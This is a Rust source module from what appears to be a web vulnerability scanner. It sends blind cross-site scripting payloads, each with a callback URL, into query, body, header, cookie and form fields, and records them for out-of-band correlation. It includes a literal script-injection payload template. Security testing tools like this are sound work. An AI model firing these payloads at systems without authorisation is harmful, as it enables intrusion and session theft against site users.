use crate::oob::{InjectionRecord, OobSession};
use crate::target_parser::Target;

/// Where a blind callback URL comes from for a given injection pass.
///
/// `Static` is the historical `-b/--blind <url>` behavior. `Oob` mints a fresh
/// per-payload interactsh URL (recorded for later correlation). `Both` sends a
/// payload for each — so `-b` and `--blind-oob` together fire both channels.
#[derive(Clone, Copy)]
pub enum CallbackSource<'a> {
    Static(&'a str),
    Oob(&'a OobSession),
    Both {
        url: &'a str,
        session: &'a OobSession,
    },
}

impl<'a> CallbackSource<'a> {
    fn static_url(&self) -> Option<&'a str> {
        match self {
            CallbackSource::Static(u) => Some(u),
            CallbackSource::Both { url, .. } => Some(url),
            CallbackSource::Oob(_) => None,
        }
    }

    fn session(&self) -> Option<&'a OobSession> {
        match self {
            CallbackSource::Oob(s) => Some(s),
            CallbackSource::Both { session, .. } => Some(session),
            CallbackSource::Static(_) => None,
        }
    }
}

/// Map an internal param-type tag to the wire `location` understood by
/// `generate_poc`. Cookies fold into `Header` (a cookie side-channel POC).
fn location_of(param_type: &str) -> &'static str {
    match param_type {
        "query" => "Query",
        "body" => "Body",
        "header" | "cookie" => "Header",
        _ => "",
    }
}

/// Whether `data` looks like an `application/x-www-form-urlencoded` body, so
/// the blind path may enumerate `&`/`=` fields from it and re-serialize them.
/// A JSON (`{`/`[`), GraphQL (`{`) or XML (`<`) body is not — splitting one on
/// `&`/`=` invents a garbage field name and re-serializes into a corrupt
/// request — so it is skipped. Requires an `=` so an opaque token body yields
/// no fields either.
fn looks_like_urlencoded_form(data: &str) -> bool {
    let trimmed = data.trim_start();
    !matches!(trimmed.as_bytes().first(), Some(b'{' | b'[' | b'<')) && trimmed.contains('=')
}

/// Placeholder the blind templates carry for the callback URL.
///
/// Custom templates are written with `{callback}` and keep it verbatim. They
/// used to be normalized to the built-in catalog's bare `{}`, and every `{}`
/// was then substituted — so a template with JavaScript in it
/// (`fetch('{callback}').catch(()=>{})`) had its empty function body replaced
/// by the callback URL too, the payload became a syntax error, and the blind
/// probe could never call home. The built-in `{}` is converted to this marker
/// instead, so a literal `{}` in a template is never touched.
const CALLBACK_MARKER: &str = "{callback}";

/// Last-resort template when the built-in catalog is somehow empty.
const FALLBACK_TEMPLATE: &str = "\"'><script src={callback}></script>";

/// Build the concrete payload(s) to send for one (param × template) slot and,
/// for any OOB source, mint+record a fresh callback URL keyed by its nonce so a
/// later interaction correlates back to this exact request.
///
/// `record_url` is the URL stored in the correlation registry (the target URL,
/// or a form's action URL), `origin` the scanned target's `state_key`.
/// `location`/`method` describe the injection point.
fn build_send_payloads(
    source: &CallbackSource<'_>,
    template: &str,
    record_url: &str,
    origin: &str,
    param: &str,
    location: &str,
    method: &str,
) -> Vec<String> {
    let mut out = Vec::with_capacity(2);
    if let Some(url) = source.static_url() {
        out.push(template.replace(CALLBACK_MARKER, url));
    }
    if let Some(session) = source.session() {
        let (url, nonce) = session.mint_url();
        let payload = template.replace(CALLBACK_MARKER, &url);
        session.registry().record(
            nonce,
            InjectionRecord {
                target_url: record_url.to_string(),
                origin_target: origin.to_string(),
                param: param.to_string(),
                location: location.to_string(),
                payload: payload.clone(),
                method: method.to_string(),
            },
        );
        out.push(payload);
    }
    out
}

/// Build the blind-XSS payload *templates* (callback placeholder still present,
/// as [`CALLBACK_MARKER`]).
///
/// When `custom_template_path` is provided, every non-empty, non-`#`-comment
/// line that contains `{callback}` is treated as a template. Lines without
/// `{callback}` are reported via stderr and dropped — the contract advertised by
/// `--custom-blind-xss-payload`. If no usable lines exist (or the file can't be
/// read), fall back to the built-in template.
fn build_blind_templates(custom_template_path: Option<&str>) -> Vec<String> {
    if let Some(path) = custom_template_path {
        match crate::utils::fs::read_bounded(
            std::path::Path::new(path),
            crate::utils::fs::MAX_FILE_READ_BYTES,
            "custom blind XSS template",
        ) {
            Ok(content) => {
                let content = content.trim_start_matches('\u{feff}');
                let mut templates: Vec<String> = Vec::new();
                let mut bad_lines = 0u32;
                for (lineno, line) in content.lines().enumerate() {
                    let trimmed = line.trim();
                    if trimmed.is_empty() || trimmed.starts_with('#') {
                        continue;
                    }
                    if trimmed.contains(CALLBACK_MARKER) {
                        templates.push(trimmed.to_string());
                    } else {
                        bad_lines += 1;
                        if bad_lines <= 3 {
                            crate::utils::log::eprintln_once(format!(
                                "Warning: --custom-blind-xss-payload line {} skipped (no {{callback}} placeholder)",
                                lineno + 1
                            ));
                        }
                    }
                }
                if !templates.is_empty() {
                    return templates;
                }
                crate::utils::log::eprintln_once(format!(
                    "Warning: --custom-blind-xss-payload {} had no usable lines — falling back to built-in",
                    path
                ));
            }
            Err(e) => {
                crate::utils::log::eprintln_once(format!(
                    "Warning: failed to read --custom-blind-xss-payload {}: {} — falling back to built-in",
                    path, e
                ));
            }
        }
    }
    // Send every built-in shape, not just the first. The catalog carries
    // distinct breakout contexts (script-src, comment-then-script, and the
    // `<img onerror>` DOM-sink vector), and only the first was ever reaching
    // the wire — so the comment-breakout and innerHTML-compatible payloads were
    // defined but never sent. Blind scanning is opt-in and low-volume, so the
    // extra requests per param are a worthwhile trade for the added coverage.
    let templates: Vec<String> = crate::payload::XSS_BLIND_PAYLOADS
        .iter()
        .map(|t| t.replace("{}", CALLBACK_MARKER))
        .collect();
    if templates.is_empty() {
        return vec![FALLBACK_TEMPLATE.to_string()];
    }
    templates
}

/// Inject blind payloads into every query/body/header/cookie param. For an OOB
/// (or `Both`) source, each (param × template) gets a fresh per-payload callback
/// URL recorded for later correlation.
pub async fn blind_scanning_with(
    target: &Target,
    source: CallbackSource<'_>,
    args: &crate::engine_options::EngineOptions,
) {
    crate::parameter_analysis::find_body_form(target, args).await;
    let templates = build_blind_templates(args.custom_blind_xss_payload.as_deref());
    let method = target.parse_method().to_string();
    let record_url = target.url.as_str();
    let origin = target.state_key();

    // Collect all params with static str types to avoid per-param String allocation
    let mut all_params: Vec<(String, &str)> = Vec::new();

    // Query params
    for (k, _v) in target.url.query_pairs() {
        all_params.push((k.into_owned(), "query"));
    }

    // Body params. The blind body path only rewrites urlencoded forms
    // (`send_blind_request` re-serializes with `urlencoded_body`), so a JSON /
    // XML / GraphQL body is skipped whole rather than split on `&`/`=` — a
    // body like `{"next":"/a?x=1"}` is one `=`-bearing segment that would
    // otherwise be parsed into a garbage field name and re-serialized into a
    // corrupt request. Names are form-decoded, because the body injector
    // matches them against `form_urlencoded::parse` output: a raw
    // `user%5Bname%5D` or `first+name` never matched its decoded self, so the
    // real field was left untouched and a new, double-encoded field appended.
    if let Some(data) = &target.data
        && looks_like_urlencoded_form(data)
    {
        for pair in data.split('&') {
            if !pair.contains('=') {
                continue;
            }
            if let Some((k, _v)) = url::form_urlencoded::parse(pair.as_bytes()).next() {
                all_params.push((k.into_owned(), "body"));
            }
        }
    }

    // Headers
    for (k, _v) in &target.headers {
        all_params.push((k.clone(), "header"));
    }

    // Cookies
    for (k, _v) in &target.cookies {
        all_params.push((k.clone(), "cookie"));
    }

    // `--ignore-param` excludes a name from every injection, stored ones too.
    let ignored = args.ignored_params();
    all_params.retain(|(name, _)| !ignored.contains(name.as_str()));

    // Send requests for each (param × template × callback channel). Custom
    // templates typically supply just one or two shapes, so the product stays
    // small.
    for (param_name, param_type) in &all_params {
        let location = location_of(param_type);
        for template in &templates {
            for payload in build_send_payloads(
                &source, template, record_url, &origin, param_name, location, &method,
            ) {
                send_blind_request(target, param_name, &payload, param_type).await;
            }
        }
    }
}

async fn send_blind_request(target: &Target, param_name: &str, payload: &str, param_type: &str) {
    use tokio::time::{Duration, sleep};
    use url::form_urlencoded;

    let client = target.build_client_or_default();
    let method = target.parse_method();

    // Headers, the User-Agent override and cookies go through the builders the
    // scan's own injectors use (`build_request`, `apply_header_overrides`, the
    // cookie branch of `url_inject::build_header_request`). This path used to
    // hand-roll them with reqwest's appending `.header()`: `--user-agent X`
    // lands in both `target.headers` and `target.user_agent`, so every blind
    // request carried two `User-Agent` headers, and the User-Agent injection —
    // the classic blind vector, since UAs end up in admin log viewers — went
    // out as `User-Agent: <payload>` *followed by* `User-Agent: X`. A
    // `-H "Cookie: …"` likewise travelled next to a second Cookie header
    // composed from `--cookies`.
    let build = || match param_type {
        "query" => {
            let mut pairs: Vec<(String, String)> = target
                .url
                .query_pairs()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect();
            let mut found = false;
            for pair in &mut pairs {
                if pair.0 == param_name {
                    pair.1 = payload.to_string();
                    found = true;
                    break;
                }
            }
            if !found {
                pairs.push((param_name.to_string(), payload.to_string()));
            }
            let query = form_urlencoded::Serializer::new(String::new())
                .extend_pairs(&pairs)
                .finish();
            let mut url = target.url.clone();
            url.set_query(Some(&query));
            crate::utils::build_request(&client, target, method.clone(), url, target.request_body())
        }
        "body" => {
            // Replace only the exact-name match's value and re-serialize. The
            // old `str::replace("{name}=", "{name}={payload}&")` never removed
            // the original value (`a=1&b=2` -> `a=PAY&1&b=2`) and matched
            // substring-colliding names (`id` also rewrote `userid`).
            let body = target.request_body().as_deref().map(|data| {
                crate::scanning::url_inject::urlencoded_body(Some(data), param_name, payload)
            });
            crate::utils::build_request(&client, target, method.clone(), target.url.clone(), body)
        }
        "header" => {
            let base = crate::utils::build_request(
                &client,
                target,
                method.clone(),
                target.url.clone(),
                target.request_body(),
            );
            crate::utils::apply_header_overrides(
                base,
                &[(param_name.to_string(), payload.to_string())],
            )
        }
        "cookie" => {
            // Injected cookie first, the target's other cookies after it.
            let others =
                crate::utils::compose_cookie_header_excluding(&target.cookies, Some(param_name));
            let cookie_header = match others {
                Some(rest) => format!("{}={}; {}", param_name, payload, rest),
                None => format!("{}={}", param_name, payload),
            };
            crate::utils::build_request_with_cookie(
                &client,
                target,
                method.clone(),
                target.url.clone(),
                target.request_body(),
                Some(cookie_header),
            )
        }
        _ => crate::utils::build_request(
            &client,
            target,
            method.clone(),
            target.url.clone(),
            target.request_body(),
        ),
    };

    // Send the request. We don't inspect the response (blind payloads report
    // out-of-band), but surface transport errors at DEBUG so users can tell a
    // delivery failure apart from a target that simply never calls back.
    if let Err(e) = crate::parameter_analysis::send_with_body(target, build).await {
        crate::dbg_log!(
            "blind request failed param={} type={}: {}",
            param_name,
            param_type,
            e
        );
    }

    if target.delay > 0 {
        sleep(Duration::from_millis(target.delay)).await;
    }
}

/// Discover HTML `<form>` elements on the target page and submit the Blind XSS
/// payload to each same-origin POST form, one request per injectable text-like
/// field. Non-text inputs (hidden, file, submit, button, image, reset,
/// checkbox, radio) and `<select>` keep their original value so CSRF tokens
/// and similar state survive the injection.
///
/// GET forms are skipped because their fields overlap with the existing
/// query-param blind injection in [`blind_scanning_with`]. Cross-origin form
/// actions are skipped to avoid unintended outbound requests. Multipart
/// forms are also skipped in this first pass.
///
/// For an OOB (or `Both`) source each field gets a fresh per-payload callback
/// URL recorded for later correlation.
pub async fn blind_scan_forms_with(
    target: &Target,
    source: CallbackSource<'_>,
    args: &crate::engine_options::EngineOptions,
) {
    use crate::parameter_analysis::discovery::{SeenForms, is_left_out, logs_out, submit_button};
    use crate::parameter_analysis::form_context::{FormContext, is_token_field};
    use crate::parameter_analysis::{Location, Param};
    use tokio::time::{Duration, sleep};

    let templates = build_blind_templates(args.custom_blind_xss_payload.as_deref());
    // For form-discovery blast we keep the first template — the form
    // probe is best-effort and using every template here multiplies
    // request count without changing detection probability much.
    let template = templates
        .first()
        .map(String::as_str)
        .unwrap_or(FALLBACK_TEMPLATE);

    let client = target.build_client_or_default();
    let origin = target.state_key();

    // Always GET the form-bearing page. Reusing target.method would POST to
    // the form handler instead of fetching the landing page that renders the
    // form, mirroring parameter_analysis::discovery::form::check_form_discovery_with.
    // Through the shared builder, which also drops a caller `Accept-Encoding`:
    // setting it by hand turns off reqwest's decompression, the page comes back
    // as compressed bytes, and no form is ever found.
    let fetch = crate::utils::build_request(
        &client,
        target,
        reqwest::Method::GET,
        target.url.clone(),
        None,
    );
    crate::record_outbound_request().await;
    let visitor = crate::target_parser::session::CookieJar::default();
    let sent = crate::target_parser::session::send_aside(target, Some(&visitor), fetch, None);
    let Ok(resp) = sent.await else {
        return;
    };
    let Ok(html) = crate::utils::http::read_body(resp).await else {
        return;
    };

    // Parse forms in a tight scope so `scraper::Html` (which is !Send) never
    // escapes across an await boundary.
    struct FormField {
        name: String,
        value: String,
        injectable: bool,
        hidden: bool,
        token: bool,
    }
    struct FormInfo {
        action: url::Url,
        fields: Vec<FormField>,
    }
    // Bounds matching form discovery (`discovery/form.rs`): each injectable
    // field is a POST whose body re-serializes every field, so one hostile
    // page with 100 000 inputs (or forms) was that many multi-MB requests.
    // Repeated forms (`SeenForms`) are folded first.
    const MAX_FORM_FIELDS: usize = 200;
    const MAX_DISTINCT_FORMS: usize = 100;
    let forms: Vec<FormInfo> = {
        let document = crate::utils::html::parse_document_bounded(&html);
        let form_sel = crate::scanning::selectors::form();
        let input_sel = crate::scanning::selectors::input_textarea_select();

        let mut out = Vec::new();
        let mut seen_forms = SeenForms::default();
        for form in document.select(form_sel) {
            if out.len() >= MAX_DISTINCT_FORMS {
                break;
            }
            let method = form.value().attr("method").unwrap_or("get");
            if !method.eq_ignore_ascii_case("post") {
                continue;
            }
            let enctype = form.value().attr("enctype").unwrap_or("");
            if enctype.eq_ignore_ascii_case("multipart/form-data") {
                continue;
            }

            let action_attr = form.value().attr("action").unwrap_or("");
            let Some(action_url) =
                crate::utils::http::resolve_probeable_form_action(&target.url, action_attr)
                    .filter(|u| args.url_in_scope(u.as_str()))
            else {
                continue;
            };

            if logs_out(&action_url, form) {
                continue;
            }
            let mut fields: Vec<FormField> = Vec::new();
            let submit = submit_button(form);
            for input in form.select(input_sel) {
                let name = input.value().attr("name").unwrap_or("").to_string();
                if name.is_empty() || is_left_out(&input, submit.as_ref()) {
                    continue;
                }
                let value = crate::parameter_analysis::discovery::control_value(&input);
                let injectable = is_injectable_input(&input) && !args.ignore_param.contains(&name);
                let hidden = input
                    .value()
                    .attr("type")
                    .is_some_and(|t| t.eq_ignore_ascii_case("hidden"));
                fields.push(FormField {
                    token: hidden && is_token_field(&name, &value),
                    name,
                    value,
                    injectable,
                    hidden,
                });
            }
            if !fields.iter().any(|f| f.injectable) {
                continue;
            }
            let names: Vec<&str> = fields.iter().map(|f| &*f.name).collect();
            let shape = format!("{action_url} {names:?}");
            let hidden = fields.iter().filter(|f| f.hidden && !f.token);
            if !seen_forms.is_new(shape, hidden.map(|f| (&*f.name, &*f.value))) {
                continue;
            }

            out.push(FormInfo {
                action: action_url,
                fields,
            });
        }
        out
    };

    for FormInfo { action, fields } in forms {
        let action_str = action.as_str().to_string();
        let pairs = fields.iter().map(|f| (&*f.name, &*f.value));
        let body = crate::parameter_analysis::discovery::encode_pairs(pairs);
        let body: std::sync::Arc<str> = body.into();
        // Submitted the way the scan submits a discovered form: whole, in the
        // page's session, with a token the server still takes.
        let form = std::sync::Arc::new(FormContext::discovered(
            target,
            action,
            fields
                .iter()
                .map(|f| (f.name.clone(), f.value.clone(), f.token)),
            crate::parameter_analysis::is_stateful(target, args),
        ));
        form.join_session(&visitor);
        // Every field is still submitted; only the injected ones are capped.
        // A payload goes into all fields of its name, so each name is sent once.
        let mut names = std::collections::HashSet::new();
        let injectable_fields: Vec<usize> = (0..fields.len())
            .filter(|&i| fields[i].injectable && names.insert(&fields[i].name))
            .take(MAX_FORM_FIELDS)
            .collect();
        for field_idx in injectable_fields {
            // One payload per callback channel (Static / Oob / Both). For OOB
            // this mints+records a fresh URL keyed to this form field.
            let field_name = &fields[field_idx].name;
            let payloads = build_send_payloads(
                &source,
                template,
                &action_str,
                &origin,
                field_name,
                "Body",
                "POST",
            );
            let param = Param {
                form_action_url: Some(action_str.clone()),
                form_fields: Some(body.clone()),
                form: Some(form.clone()),
                ..Param::new(field_name.clone(), "", Location::Body)
            };
            for payload in &payloads {
                crate::record_outbound_request().await;
                let sent = crate::scanning::url_inject::send_injection(
                    &client, target, &param, payload, None,
                )
                .await;
                if let Err(e) = sent {
                    crate::dbg_log!(
                        "blind form request failed action={} field_idx={}: {}",
                        action_str,
                        field_idx,
                        e
                    );
                }

                if target.delay > 0 {
                    sleep(Duration::from_millis(target.delay)).await;
                }
            }
        }
    }
}

/// Returns true when an `input`/`textarea`/`select` node accepts free-form
/// user-controlled text, so substituting the Blind XSS payload there makes
/// sense. Non-text-bearing inputs (hidden, file, submit, button, image,
/// reset, checkbox, radio) and `<select>` keep their original value so CSRF
/// tokens and option choices survive.
fn is_injectable_input(el: &scraper::element_ref::ElementRef<'_>) -> bool {
    let tag = el.value().name();
    if tag.eq_ignore_ascii_case("textarea") {
        return true;
    }
    if !tag.eq_ignore_ascii_case("input") {
        // `<select>` and anything else: not free-form text.
        return false;
    }
    // <input> defaults to type="text" when the attribute is missing or
    // unrecognized. Treat the well-known text-bearing types as injectable.
    let ty = el.value().attr("type").unwrap_or("text");
    [
        "text", "search", "url", "email", "tel", "password", "number",
    ]
    .iter()
    .any(|known| ty.eq_ignore_ascii_case(known))
}

#[cfg(test)]
mod tests;
